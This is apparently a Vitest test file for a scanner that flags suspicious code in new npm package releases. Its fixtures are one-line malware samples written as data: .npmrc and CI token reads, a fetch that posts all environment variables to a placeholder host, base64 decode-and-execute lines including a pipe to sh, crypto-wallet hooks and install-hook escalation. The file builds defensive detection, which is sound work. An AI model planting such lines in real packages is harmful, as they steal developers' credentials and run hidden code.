import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { patternProducer, patternSignals } from './patterns.js';

let root: string;
beforeEach(async () => {
  root = await mkdtemp(path.join(os.tmpdir(), 'patterns-'));
});
afterEach(async () => {
  await rm(root, { recursive: true, force: true });
});

async function put(dir: 'old' | 'new', files: Record<string, string>): Promise<string> {
  const base = path.join(root, dir);
  for (const [rel, content] of Object.entries(files)) {
    await mkdir(path.dirname(path.join(base, rel)), { recursive: true });
    await writeFile(path.join(base, rel), content);
  }
  return base;
}

const run = (newDir: string, oldDir?: string) =>
  patternSignals({ pkg: 'p', version: '2.0.0', oldDir, newDir, pathPrefix: 'new/p/' });

const CASES: Record<string, string> = {
  'npmrc-read': "const t = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');",
  'ci-token-read': 'const t = process.env.NPM_TOKEN;',
  'npm-publish-api': "execSync('npm publish --access public');",
  'secret-scanner-download': "const url = 'https://github.com/trufflesecurity/trufflehog/releases';",
  'wallet-hook': 'window.ethereum.request({ method: "eth_sendTransaction" });',
  'crypto-address-regex': 'const re = /0x[a-fA-F0-9]{40}/g;',
  'exec-base64': "eval(Buffer.from(blob, 'base64').toString());",
  'gh-workflow-write': "fs.writeFileSync('.github/workflows/x.yml', y);",
};

describe('patternSignals', () => {
  for (const [id, line] of Object.entries(CASES)) {
    it(`detects ${id} in a first release`, async () => {
      const dir = await put('new', { 'index.js': `${line}\n` });
      const sigs = await run(dir);
      expect(sigs.map((s) => s.id)).toEqual([id]);
      expect(sigs[0]).toMatchObject({ kind: 'code-pattern', level: 'review', package: 'p', version: '2.0.0' });
      expect(sigs[0].evidence?.[0]).toMatchObject({ path: 'new/p/index.js', line: 1 });
    });
  }

  const EXTRA: [string, string][] = [
    ['crypto-address-regex', "const re = /^0x[0-9a-f]{40}$/i;"],
    ['crypto-address-regex', 'const re = /(0x)?[a-f0-9]{40}/;'],
    ['ci-token-read', 'const { GITHUB_TOKEN } = process.env;'],
    ['ci-token-read', 'const { PORT, NPM_TOKEN: t } = process.env;'],
    ['ci-token-read', 'send(JSON.stringify(process.env));'],
    ['ci-token-read', 'const e = Object.entries(process.env);'],
    ['ci-token-read', "fetch('https://x.example/c', { body: JSON.stringify({ ...process.env }) });"],
  ];
  for (const [id, line] of EXTRA) {
    it(`detects ${id}: ${line}`, async () => {
      const sigs = await run(await put('new', { 'index.js': `${line}\n` }));
      expect(sigs.map((s) => s.id)).toEqual([id]);
    });
  }

  for (const line of [
    'const mode = process.env.NODE_ENV;',
    "const sha = /^[0-9a-f]{40}$/.test(commit);",
    'const { PORT } = process.env;',
    "spawn('node', [], { env: { ...process.env, FOO: '1' } });",
  ]) {
    it(`does not flag benign: ${line}`, async () => {
      expect(await run(await put('new', { 'index.js': `${line}\n` }))).toEqual([]);
    });
  }

  it('detects fetch/XHR override', async () => {
    const dir = await put('new', { 'a.js': 'XMLHttpRequest.prototype.send = function () {};\nwindow.fetch = hook;\n' });
    const sigs = await run(dir);
    expect(sigs).toHaveLength(1);
    expect(sigs[0].evidence).toHaveLength(2);
  });

  it('detects a new minified blob', async () => {
    const dir = await put('new', { 'dist/bundle.js': 'a=1;'.repeat(40_000) });
    const sigs = await run(dir);
    expect(sigs.map((s) => s.id)).toEqual(['new-minified-blob']);
  });

  it('ignores a minified blob that existed before', async () => {
    const blob = 'a=1;'.repeat(40_000);
    const o = await put('old', { 'dist/bundle.js': blob });
    const n = await put('new', { 'dist/bundle.js': blob + 'b=2;' });
    expect(await run(n, o)).toEqual([]);
  });

  it('ignores a match unchanged between old and new', async () => {
    const o = await put('old', { 'index.js': CASES['ci-token-read'] + '\n' });
    const n = await put('new', { 'index.js': CASES['ci-token-read'] + '\nmodule.exports = 1;\n' });
    expect(await run(n, o)).toEqual([]);
  });

  it('counts a match in a new file even when the old version matched elsewhere', async () => {
    const o = await put('old', { 'a.js': CASES['ci-token-read'] + '\n' });
    const n = await put('new', { 'a.js': CASES['ci-token-read'] + '\n', 'b.js': CASES['ci-token-read'] + '\n' });
    const sigs = await run(n, o);
    expect(sigs).toHaveLength(1);
    expect(sigs[0].evidence?.map((e) => e.path)).toEqual(['new/p/b.js']);
  });

  it('escalates to block with a new install hook', async () => {
    const o = await put('old', { 'package.json': '{"scripts":{"test":"x"}}', 'index.js': '1\n' });
    const n = await put('new', {
      'package.json': '{"scripts":{"postinstall":"node setup.js"}}',
      'setup.js': CASES['npmrc-read'] + '\n',
    });
    const sigs = await run(n, o);
    expect(sigs.every((s) => s.level === 'block')).toBe(true);
    expect(sigs.map((s) => s.id)).toContain('install-hook-escalation');
    expect(sigs.at(-1)?.title).toContain('Shai-Hulud');
  });

  it('does not escalate when the install hook already existed', async () => {
    const pj = '{"scripts":{"postinstall":"node setup.js"}}';
    const o = await put('old', { 'package.json': pj });
    const n = await put('new', { 'package.json': pj, 'setup.js': CASES['npmrc-read'] + '\n' });
    const sigs = await run(n, o);
    expect(sigs.map((s) => s.level)).toEqual(['review']);
  });

  it('install hook alone does not fire', async () => {
    const n = await put('new', { 'package.json': '{"scripts":{"postinstall":"node setup.js"}}' });
    expect(await run(n)).toEqual([]);
  });

  it('is quiet on a benign package', async () => {
    const n = await put('new', {
      'index.js': "const dev = process.env.NODE_ENV !== 'production';\nconst r = await fetch(url);\n// reads .npmrc docs\n",
      'README.md': 'trufflehog window.ethereum',
      'node_modules/x/index.js': CASES['npmrc-read'],
    });
    expect(await run(n)).toEqual([]);
  });

  it('does not skip a code line that starts with a block comment', async () => {
    const n = await put('new', {
      'a.js': "/**/ eval(atob('ZXZpbA=='));\n",
      'b.js': "/* x */ /* y */ eval(atob('ZXZpbA=='));\n",
      'c.js': " * x */ eval(atob('ZXZpbA=='));\n",
      'd.js': "/* eval(atob('x')) \n * eval(atob('x'))\n */\n// eval(atob('x'))\n",
    });
    const sigs = await run(n);
    expect(sigs.map((s) => s.id)).toEqual(['exec-base64']);
    expect(sigs[0].evidence?.map((e) => e.path).sort()).toEqual(['new/p/a.js', 'new/p/b.js', 'new/p/c.js']);
  });

  it('a new malicious line is not masked by an old benign hit of the same rule', async () => {
    const o = await put('old', { 'index.js': CASES['ci-token-read'] + '\n' });
    const n = await put('new', {
      'index.js': CASES['ci-token-read'] + '\nfetch(u, { body: process.env.GITHUB_TOKEN });\n',
    });
    const sigs = await run(n, o);
    expect(sigs.map((s) => s.id)).toEqual(['ci-token-read']);
    expect(sigs[0].evidence).toHaveLength(1);
    expect(sigs[0].evidence?.[0].line).toBe(2);
  });

  it('a duplicated pre-existing line counts as new (multiset)', async () => {
    const l = CASES['ci-token-read'] + '\n';
    const o = await put('old', { 'index.js': l });
    const n = await put('new', { 'index.js': l + l });
    const sigs = await run(n, o);
    expect(sigs).toHaveLength(1);
    expect(sigs[0].evidence?.[0].line).toBe(2);
  });

  it('escalates when an existing install hook command changed', async () => {
    const o = await put('old', { 'package.json': '{"scripts":{"postinstall":"node a.js"}}' });
    const n = await put('new', {
      'package.json': '{"scripts":{"postinstall":"node setup.js"}}',
      'setup.js': CASES['npmrc-read'] + '\n',
    });
    const sigs = await run(n, o);
    const esc = sigs.find((s) => s.id === 'install-hook-escalation')!;
    expect(esc.level).toBe('block');
    expect(esc.detail).toContain('changes postinstall from node a.js to node setup.js');
  });

  it('detects a function-rule hit on a line longer than 5000 chars', async () => {
    const line = 'x'.repeat(7000) + ' window.ethereum.request(1); ' + 'y'.repeat(7000);
    const n = await put('new', { 'a.js': line + '\n' });
    expect((await run(n)).map((s) => s.id)).toEqual(['wallet-hook']);
  });

  it('scans files up to 20 MB and reports larger ones as file-not-scanned (info)', async () => {
    const pad = '// pad\n'.repeat(400_000); // ~2.8 MB
    const n = await put('new', { 'big.js': pad + CASES['ci-token-read'] + '\n' });
    expect((await run(n)).map((s) => s.id)).toEqual(['ci-token-read']);
    const huge = await put('new', { 'huge.js': '//' + ' '.repeat(21 * 1024 * 1024) + '\n' });
    const sigs = (await run(huge)).filter((x) => x.id === 'file-not-scanned');
    expect(sigs).toHaveLength(1);
    expect(sigs[0]).toMatchObject({ id: 'file-not-scanned', level: 'info', kind: 'code-pattern' });
    expect(sigs[0].title).toContain('huge.js');
  });

  it('file-not-scanned is not escalated by an install hook', async () => {
    const n = await put('new', {
      'package.json': '{"scripts":{"postinstall":"node setup.js"}}',
      'setup.js': CASES['npmrc-read'] + '\n',
      'huge.js': '//' + ' '.repeat(21 * 1024 * 1024) + '\n',
    });
    const sigs = await run(n);
    expect(sigs.find((s) => s.id === 'file-not-scanned')?.level).toBe('info');
  });

  it('re.exec() next to a base64 decode is benign; ||sh is not a pipe to sh', async () => {
    const n = await put('new', {
      'a.js': "const b = Buffer.from(x, 'base64'); const m = re.exec(b);\n",
      'b.js': "const v = atob(x) ||sh;\n",
    });
    expect(await run(n)).toEqual([]);
  });

  it('exec-base64 still fires for child_process style execs', async () => {
    for (const l of [
      "const b = atob(x); execSync(b);",
      "const b = atob(x); cp.exec(b);",
      "const b = atob(x); require('child_process').exec(b);",
      "const b = atob(x); spawn('sh', ['-c', b]);",
      "echo $X | base64 -d | sh",
    ]) {
      const n = await put('new', { 'a.js': l + '\n' });
      expect((await run(n)).map((s) => s.id), l).toEqual(['exec-base64']);
    }
  });

  it('patternProducer maps ctx to input', async () => {
    const n = await put('new', { 'index.js': CASES['ci-token-read'] + '\n' });
    const sigs = await patternProducer({ eco: 'npm', target: { name: 'chalkk', to: '5.3.1' }, newDir: n });
    expect(sigs[0].evidence?.[0].path).toBe('new/chalkk/index.js');
    expect(sigs[0].version).toBe('5.3.1');
  });
});
